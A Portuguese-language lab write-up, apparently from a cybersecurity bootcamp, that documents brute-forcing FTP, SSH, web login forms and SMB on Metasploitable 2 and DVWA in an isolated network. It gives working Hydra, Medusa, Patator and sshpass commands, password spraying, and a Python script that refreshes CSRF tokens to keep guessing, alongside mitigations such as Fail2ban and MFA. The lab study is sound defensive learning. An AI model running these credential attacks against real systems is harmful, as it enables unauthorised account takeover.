# 🛡️ Desafio: Simulando Ataques de Força Bruta com Kali Linux

> Bootcamp Santander Cibersegurança do Zero à Prática (DIO) — *Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux*

<p align="center">
  <img src="images/01-lab-kali-metasploitable.jpg" alt="Laboratório Kali Linux e Metasploitable 2 em rede Host-Only" width="32%" />
  <img src="images/02-dvwa-f12-network.jpg" alt="Inspeção do formulário DVWA no DevTools" width="32%" />
  <img src="images/03-medusa-smb-sucesso.jpg" alt="Medusa encontrando credencial no SMB" width="32%" />
</p>

---

## 📌 Sobre o projeto

Montei um laboratório isolado no VirtualBox para testar ataques de força bruta em serviços reais de autenticação (FTP, SSH, Web/DVWA e SMB) e validar como cada defesa barra essas tentativas.

Tudo rodou em máquinas virtuais minhas, em rede **Host-Only** sem acesso à internet, seguindo a Lei 12.737/2012. A ideia foi testar cada comando na prática, anotar os erros que apareceram no caminho (como a incompatibilidade de algoritmos do OpenSSH antigo) e conferir o efeito das mitigações.

---

## 🎯 Objetivos de aprendizagem

- Compreender ataques de força bruta em diferentes serviços (FTP, SSH, Web, SMB)
- Utilizar Kali Linux, Hydra, Medusa e Patator para auditoria de segurança
- Construir e entender wordlists (dicionários) de usuários e senhas
- Reconhecer vulnerabilidades comuns e propor medidas de mitigação
- Documentar processos técnicos e usar o GitHub como portfólio

---

## 🧰 Ambiente do laboratório

| Item | Descrição |
|---|---|
| Hipervisor | Oracle VirtualBox |
| VM 1 (Atacante) | Kali Linux 2026.3 (VirtualBox AMD64) |
| VM 2 (Alvo) | Metasploitable 2 (Ubuntu 8.04, propósito didático) |
| Rede | **Host-Only** (rede interna isolada, sem internet) |
| Alvo (IP) | `192.168.56.102` |
| Atacante (IP) | `192.168.56.x` |

### Configuração de rede (passo a passo)

1. **VirtualBox → Configurações da VM → Rede**
   - Adaptador 1 → *Conectar em:* **Rede Somente Host (Host-Only)**
   - Repetir nas **duas** VMs.
2. **Snapshot** das duas VMs tirado **antes** dos testes (permite reverter tudo em segundos).
3. Descobrir o IP do alvo (no console do Metasploitable):

```bash
ip a
# eth0 → inet 192.168.56.102/24
```

4. Confirmar conectividade (no Kali):

```bash
ip a                       # confirmar que o Kali também está em 192.168.56.x
ping -c 3 192.168.56.102   # deve responder
```

### Reconhecimento com Nmap

```bash
# hosts vivos na rede
nmap -sn 192.168.56.0/24

# versões dos serviços abertos no alvo
nmap -sV 192.168.56.102
```

Serviços relevantes encontrados no Metasploitable 2:

| Porta | Serviço | Observação |
|---|---|---|
| 21 | FTP | vsftpd 2.3.4 |
| 22 | SSH | **OpenSSH 4.7p1 (2008) — legado** |
| 23 | Telnet | |
| 80 | HTTP | |
| 139/445 | SMB | alvo do *password spraying* com Medusa |

---

## 📚 Wordlists utilizadas

```bash
# A rockyou já vem no Kali, mas comprimida (14.344.391 senhas)
gunzip -c /usr/share/wordlists/rockyou.txt.gz > ~/rockyou.txt
wc -l ~/rockyou.txt        # conferir: 14344391
```

> ⚠️ A pasta `/usr/share/wordlists/` pertence ao **root**. Se o `gunzip` direto der
> `Permission denied`, use o `-c > ~/arquivo` acima (ou `sudo gunzip ...`).

Listas pequenas para os primeiros testes (dicionário + senhas padrão do alvo):

```bash
cat > ~/usuarios.txt << 'EOF'
msfadmin
user
service
postgres
root
EOF

printf "123456\npassword\nmsfadmin\nadmin\ntoor\n" > ~/senhas.txt
```

> 📁 Arquivos incluídos neste repositório: `wordlists/usuarios.txt`, `wordlists/senhas.txt`

---

## ⚔️ Teste 1 — Força bruta em FTP (Hydra)

**Vitória inicial.** O FTP não usa troca de algoritmos modernos, então o Hydra ataca direto.

```bash
hydra -l msfadmin -P ~/senhas.txt ftp://192.168.56.102 -t 4 -f -V
```

**Anatomia do comando:**

| Flag | Significado |
|---|---|
| `-l msfadmin` | um único usuário (minúsculo) |
| `-L arquivo` | **lista** de usuários (maiúsculo) |
| `-P arquivo` | **lista** de senhas |
| `-t 4` | 4 tentativas em paralelo (threads) |
| `-f` | parar no primeiro acerto |
| `-V` | modo verboso: mostra cada tentativa |

**Resultado:**

```
[21][ftp] host: 192.168.56.102   login: msfadmin   password: msfadmin
1 of 1 target successfully completed, 1 valid password found
```

**Validação do acesso:**

```bash
ftp 192.168.56.102     # usuário: msfadmin  |  senha: msfadmin
```

> 📷 Evidência: `images/01-hydra-ftp-sucesso.png`

---

## ⚠️ Teste 2 — Força bruta em SSH (problema real encontrado)

O comando "padrão do livro" **falha** neste laboratório:

```bash
hydra -L ~/usuarios.txt -P ~/senhas.txt ssh://192.168.56.102 -t 4 -f -V
```

O Hydra inicia corretamente (25 tentativas = 5 usuários × 5 senhas) **mas não conclui**:

```
[ERROR] could not connect to ssh://192.168.56.102:22 - kex error :
 no match for method mac algo
 server [hmac-md5,hmac-sha1,umac-64@openssh.com,hmac-ripemd160,...],
 client [hmac-sha2-256-etm@openssh.com,hmac-sha2-512-etm@openssh.com,...]
```

### 🔍 Causa raiz (aprendizado importante)

Não é senha errada: é **falha de negociação (`kex`) antes de qualquer tentativa de login**.

| Lado | Algoritmos suportados | Idade |
|---|---|---|
| Servidor (Metasploitable 2 / OpenSSH 4.7p1) | `hmac-md5`, `hmac-sha1`, `hmac-ripemd160` | antigos (2008) |
| Cliente (Kali 2026 / OpenSSH moderno) | `hmac-sha2-256`, `hmac-sha2-512` | modernos |

Sem **interseção** de algoritmos, o cliente recusa a conexão — comportamento **intencional e correto**
por segurança: os algoritmos antigos são considerados inseguros.

### 🔧 Contorna o problema (mantendo o aprendizado)

**a) Confirmar o diagnóstico:**

```bash
nmap -sV -p 22 192.168.56.102
# → OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)

ssh -Q mac | grep sha1     # o cliente moderno NÃO oferece mais hmac-sha1
```

**b) Validar manualmente com o cliente SSH, reabilitando os algoritmos legados:**

```bash
ssh -o HostKeyAlgorithms=+ssh-rsa \
    -o KexAlgorithms=+diffie-hellman-group1-sha1 \
    -o MACs=+hmac-sha1 \
    msfadmin@192.168.56.102
```

**c) Automatizar com Patator** (usa `paramiko`, que aceita algoritmos antigos):

```bash
sudo apt install patator

patator ssh_login host=192.168.56.102 \
  user=FILE0 password=FILE1 \
  0=~/usuarios.txt 1=~/senhas.txt \
  -x ignore:mesg='Authentication failed.'
```

**d) Ou com loop `sshpass`** (força bruta "na mão", ótima para entender a lógica):

```bash
sudo apt install sshpass

for u in $(cat ~/usuarios.txt); do
  for p in $(cat ~/senhas.txt); do
    sshpass -p "$p" ssh -o StrictHostKeyChecking=no \
      -o HostAlgorithms=+ssh-rsa \
      -o KexAlgorithms=+diffie-hellman-group1-sha1 \
      -o MACs=+hmac-sha1 \
      -o PreferredAuthentications=password \
      -o ConnectTimeout=3 \
      "$u@192.168.56.102" "id" >/dev/null 2>&1 \
      && echo ">>> ACHEI: $u / $p"
  done
done
```

> 💡 **Lição de mercado:** saber lidar com *sistemas legados* é habilidade real de pentester.
> A ferramenta falhar também é resultado — e precisa estar no relatório.

> 📷 Evidências: `images/02-hydra-ssh-erro-kex.png`, `images/03-patator-ssh.png`

---

## 🌐 Teste 3 — Formulário Web (Hydra `http-post-form`)

### Passo obrigatório antes de atacar: identificar a requisição

1. Abrir a página de login no navegador → **F12** → aba **Network** → marcar *Preserve log*
2. Tentar logar com credenciais erradas de propósito
3. Anotar: **método** (POST?), **nomes dos campos**, **mensagem de erro**, **existe `csrf_token`?**

Confirmar com `curl` (mostra a resposta crua):

```bash
curl -i -d "usuario=admin&senha=errada" http://192.168.56.104/login.php | head -30
```

### Estrutura do comando

```
hydra -L usuarios.txt -P senhas.txt <IP> http-post-form "/caminho:campos:texto_de_falha"
                                                  └───┬───┘└──┬──┘└─────┬──────┘
                                                     URL    campos   erro exibido
```

**Exemplos:**

```bash
# Formulário HTML simples
hydra -L ~/usuarios.txt -P ~/senhas.txt 192.168.56.104 http-post-form \
  "/login.php:usuario=^USER^&senha=^PASS^:Usuário ou senha inválidos" -t 4 -f -V

# Condição de SUCESSO (quando a mensagem de erro é confusa)
hydra ... http-post-form "/login:usuario=^USER^&senha=^PASS^:S=Bem-vindo"

# Login que exige cookie
hydra ... http-post-form "/login:usuario=^USER^&senha=^PASS^:F=erro" -t 2 \
  -H "Cookie: PHPSESSID=abc123"
```

### 🚧 Limitação: token CSRF

Apps modernos enviam um campo oculto (`csrf_token`) que **muda a cada requisição**.
O Hydra **não** regenera esse token → todas as tentativas falham.

Solução didática (script Python próprio, buscando um token novo a cada tentativa):

```python
import requests
from bs4 import BeautifulSoup

URL = "http://192.168.56.104/login"

usuarios = ["admin", "user1", "joao"]
senhas   = ["admin123", "123456", "senha"]

for u in usuarios:
    for p in senhas:
        s = requests.Session()                              # mantém o cookie da sessão
        r = s.get(URL)                                      # 1. obtém o formulário
        soup = BeautifulSoup(r.text, "html.parser")
        campo = soup.find("input", {"name": "csrf_token"})  # 2. extrai o token
        token = campo["value"] if campo else ""

        r2 = s.post(URL, data={                             # 3. envia com o token novo
            "usuario": u, "senha": p, "csrf_token": token
        })

        if "inválidos" not in r2.text:                      # 4. o erro sumiu = acertou
            print(f"[+] ACHEI -> {u}:{p}")
            break
    else:
        continue
    break
```

> 📁 Script incluído: `scripts/bruteforce_web.py`
> Alternativa profissional: **Burp Suite Community → Intruder** (com busca automática do token).

> 📷 Evidência: `images/04-dvwa-http-post-form.png`

---

## 🔐 Estudo de caso extra — Painel Web com Firebase Auth

Análise de um painel administrativo real (projeto de testes do autor) para aplicar os conceitos
em uma arquitetura moderna.

### O que foi analisado

| Item | Achado |
|---|---|
| Tipo de login | **Firebase Authentication** (não é POST para servidor próprio) |
| Campos do formulário | `E-MAIL`, `SENHA`, botão "Entrar no Painel" |
| Endpoint real | `identitytoolkit.googleapis.com/v1/accounts:signInWithPassword` (Google) |
| Usuários existentes | 1 usuário (verificado no console do Firebase) |
| Dados | Firestore, coleção `produtos` |

### 🧠 Por que o Hydra `http-post-form` **não** se aplica aqui

- O navegador **não envia a senha para o site**: ele chama a API REST do **Google**.
- Não existe URL `/login` com campos HTML → o Hydra não tem "alvo" para montar o payload.
- A resposta é **JSON** (`EMAIL_NOT_FOUND`, `INVALID_PASSWORD`) com **HTTP 400**, não HTML.
- O alvo real seria infraestrutura **de terceiros** (Google/Firebase), com **rate limiting** e políticas
  anti-abuso próprias — atacar ali afronta os termos de uso e não é Ethical Hacking.

### ✅ Como testar corretamente: Firebase Auth **Emulator** (local)

```bash
npm install -g firebase-tools
firebase login
firebase init emulators        # marcar Authentication + Firestore
firebase emulators:start --only auth,firestore
# Emulador disponível em http://127.0.0.1:9099
```

Com o emulador no ar, cria-se usuários de teste com senhas fracas **de propósito** e executa-se o
ataque em ambiente 100% local (ver `scripts/firebase_bruteforce.py`).

### 🚨 Ponto de atenção: Regras do Firestore

Se as regras estiverem como `allow read, write: if true;`, **qualquer pessoa lê e escreve o banco
inteiro sem autenticação** — falha crítica, mais grave que uma senha fraca.
Verificação obrigatória em todo projeto Firebase:

```
match /{document=**} {
  allow read, write: if request.auth != null;   // ✅ exigir autenticação
}
```

> 📁 Script incluído: `scripts/firebase_bruteforce.py`

---

## 🛡️ Medidas de mitigação propostas

| Defesa | Como implementar |
|---|---|
| **Rate limiting** | Bloquear/atrasar após N tentativas do mesmo IP em janela de tempo |
| **Lockout de conta** | Bloquear temporariamente após N falhas (cuidado com DoS ao usuário legítimo) |
| **MFA / 2FA** | Segundo fator — **a mitigação mais eficaz**; força bruta não passa |
| **CAPTCHA** | Exigir após poucas falhas, encarecendo a automação |
| **Política de senha forte** | Mínimo 12+ caracteres; senhas longas não existem nas wordlists comuns |
| **Mensagens genéricas** | Não revelar se o usuário existe ("usuário ou senha inválidos") |
| **Proteção contra enumeração de e-mail** | Firebase Auth → *Email enumeration protection* |
| **App Check / reCAPTCHA** | Exigir token válido nas chamadas de autenticação |
| **Log e detecção** | Registrar tentativas falhas por IP/usuário; monitorar `/var/log/auth.log` |
| **Fail2ban** | Banir IPs com excesso de falhas |
| **Desativar serviços legados** | Migrar OpenSSH antigo, desativar Telnet/FTP sem TLS |
| **Regras de banco fechadas** | Firestore/Storage exigindo `request.auth != null` |

### Fail2ban (exemplo no Linux)

```bash
sudo apt install fail2ban
sudo cp /etc/fail2ban/jail.conf /etc/fail2ban/jail.local
# editar jail.local:
#   [sshd]  enabled = true
#   maxretry = 5
#   bantime  = 600

sudo systemctl restart fail2ban
sudo fail2ban-client status sshd
```

> 🔁 **Ciclo de validação:** após aplicar as defesas, repetir o ataque e **comprovar a falha**.
> É a evidência que transforma o exercício em conhecimento.

> 📷 Evidência: `images/05-fail2ban-bloqueio.png`

---

## 📊 Resumo dos resultados

| # | Alvo | Ferramenta | Resultado | Observação |
|---|---|---|---|---|
| 1 | FTP :21 | Hydra | ✅ Sucesso | credencial padrão do lab encontrada |
| 2 | SSH :22 | Hydra | ❌ Falhou | `kex error`: OpenSSH legado × cliente moderno |
| 2b | SSH :22 | Patator / ssh+sshpass | ✅ Sucesso | algoritmos legados reabilitados |
| 3 | Web (DVWA) | Hydra `http-post-form` | ✅ Sucesso | `admin:password` encontrado em `/dvwa/login.php` |
| 3b | Web com CSRF | Python (requests) | ⏳ | script pronto (`bruteforce_web.py`) |
| 4 | SMB :445 | Medusa | ✅ Sucesso | `msfadmin:msfadmin` (`ADMIN$ - Access Allowed`) |
| 5 | Painel Firebase | Análise + Emulator | ✅ Analisado | Hydra não se aplica; uso de API REST |

Legenda: ✅ concluído · ❌ falhou (documentado) · ⏳ pendente

---

## ▶️ Medusa — SMB e Password Spraying (Concluído)

O laboratório oficial do desafio usa **Medusa** em **SMB**, com enumeração de usuários e
*password spraying* (poucas senhas × muitos usuários, evitando lockout).

```bash
# Força bruta SMB
medusa -h 192.168.56.102 -U ~/usuarios.txt -P ~/senhas.txt -M smbnt -t 4 -f

# Password spraying (1 senha comum contra a lista de usuários)
medusa -h 192.168.56.102 -U ~/usuarios.txt -p "Senha@123" -M smbnt

# Enumerar usuários via SMB antes
enum4linux -a 192.168.56.102 | grep -i user
smbclient -L //192.168.56.102 -N
```

**Resultado obtido:**

```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

### Comparação entre ferramentas

| Ferramenta | Melhor para | Diferencial |
|---|---|---|
| **Hydra** | SSH, FTP, formulários simples | muitos protocolos, muito difundida |
| **Medusa** | SMB, paralelismo por host | foco do bootcamp |
| **Ncrack** | SSH, RDP, VNC | integra com o ecossistema Nmap |
| **Patator** | casos complexos / respostas dinâmicas | módulos flexíveis |
| **John the Ripper** | hashes já capturados (offline) | não faz ataque de login |
| **WPScan** | WordPress | específica para CMS |

---

## 📖 Glossário rápido

- **Brute force (força bruta):** testar todas as combinações possíveis de senha
- **Dictionary attack (dicionário):** testar senhas prováveis de uma lista (wordlist)
- **Password spraying:** poucas senhas comuns contra **muitos** usuários, para não bloquear contas
- **Credential stuffing:** reaproveitar credenciais vazadas de outro serviço
- **Wordlist:** arquivo com uma entrada por linha (usuários ou senhas)
- **Lockout:** bloqueio da conta após tentativas falhas
- **Rate limiting:** limitação da taxa de requisições
- **MFA:** autenticação multifator
- **CSRF token:** token anti-falsificação que muda a cada requisição
- **Kex:** troca de chaves (negociação inicial) do protocolo SSH

---

## 🗂️ Estrutura do repositório

```
.
├── README.md
├── images/
│   ├── 01-hydra-ftp-sucesso.png
│   ├── 02-hydra-ssh-erro-kex.png
│   ├── 03-patator-ssh.png
│   ├── 04-dvwa-http-post-form.png
│   └── 05-fail2ban-bloqueio.png
├── wordlists/
│   ├── usuarios.txt
│   └── senhas.txt
└── scripts/
    ├── bruteforce_web.py
    └── firebase_bruteforce.py
```

---

## 💡 Aprendizados finais

1. **A ferramenta é a parte fácil** — o difícil é entender o alvo (protocolo, resposta, proteções).
2. **Erros são resultados**: o `kex error` do SSH rendeu mais aprendizado que um ataque bem-sucedido.
3. **Ataque e defesa são o mesmo estudo**: cada ataque precisa virar uma mitigação testada.
4. **Contexto moderno muda tudo**: apps com Firebase/OAuth/MFA não se resolvem com Hydra.
5. **Ética e legalidade primeiro**: só se testa o que é seu ou autorizado (Lei 12.737/2012).

---

## ⚖️ Aviso legal

Todo o conteúdo aqui apresentado foi executado **exclusivamente em laboratório próprio e isolado**
(redes host-only e/ou emuladores locais), com finalidade **educacional**.

Utilizar estas técnicas contra sistemas de terceiros **sem autorização formal e por escrito** é
crime no Brasil (Lei nº 12.737/2012 — "Lei Carolina Dieckmann"), além de violar a LGPD e os
termos de uso dos provedores de serviços.

---

## 📚 Referências

- [Kali Linux — Site oficial](https://www.kali.org/)
- [Hydra / THC](https://github.com/vanhauser-thc/thc-hydra)
- [Medusa — Documentação](http://www.foofus.net/jmk/medusa/medusa.html)
- [Patator](https://github.com/lanjelot/patator)
- [DVWA — Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Metasploitable 2](https://docs.rapid7.com/metasploit/metasploitable-2/)
- [Nmap — Livro oficial](https://nmap.org/book/)
- [Firebase Auth REST API](https://firebase.google.com/docs/reference/rest/auth)
- [Firebase — Regras de segurança do Firestore](https://firebase.google.com/docs/firestore/security/get-started)
- [GitHub Quick Start (DIO)](https://github.com/digitalinnovationone/github-quickstart)
- [Documentação do GitHub](https://docs.github.com/)
- [Sintaxe Markdown](https://docs.github.com/pt/get-started/writing-on-github/getting-started-with-writing-and-formatting-on-github/basic-writing-and-formatting-syntax)

---

<p align="center">
  Desafio desenvolvido para o <strong>Bootcamp Santander Cibersegurança do Zero à Prática — DIO</strong><br>
  <em>Segurança da Informação · Ethical Hacking · Documentação técnica</em>
</p>
